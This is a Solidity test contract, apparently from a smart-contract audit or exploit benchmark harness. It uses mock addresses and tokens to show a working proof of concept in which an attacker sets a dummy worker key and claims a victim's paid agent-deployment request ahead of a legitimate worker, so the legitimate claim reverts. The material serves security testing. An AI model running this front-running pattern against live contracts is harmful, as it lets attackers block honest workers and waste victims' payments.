// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L00_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(address victim, bytes32 projectId, string memory proposal)
        private
        returns (bytes32 requestID)
    {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId,
            proposal,
            address(0),
            "https://example.invalid",
            address(mockToken)
        );
    }

    function _claim(address worker, bytes32 projectId, bytes32 requestID) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _probeClaim(address worker, bytes32 projectId, bytes32 requestID, string memory label)
        private
        returns (bool)
    {
        vm.prank(worker);
        return _probe(
            label,
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId, requestID)
        );
    }

    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        address legitWorker = address(0xC0FFEE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();
        _fundVictim(victim);

        bytes32 projectA = bytes32(uint256(1));
        bytes32 requestA = _createRequest(victim, projectA, "proposalA");
        bool okBefore = _probeClaim(legitWorker, projectA, requestA, "legitWorkerClaim");
        assertTrue(okBefore, "legit claim before attack failed");

        bytes32 projectB = bytes32(uint256(2));
        bytes32 requestB = _createRequest(victim, projectB, "proposalB");

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        _claim(attacker, projectB, requestB);

        bool okAfter = _probeClaim(legitWorker, projectB, requestB, "legitWorkerClaim");
        assertFalse(okAfter, "legit claim after attacker hoard should revert");
    }
}
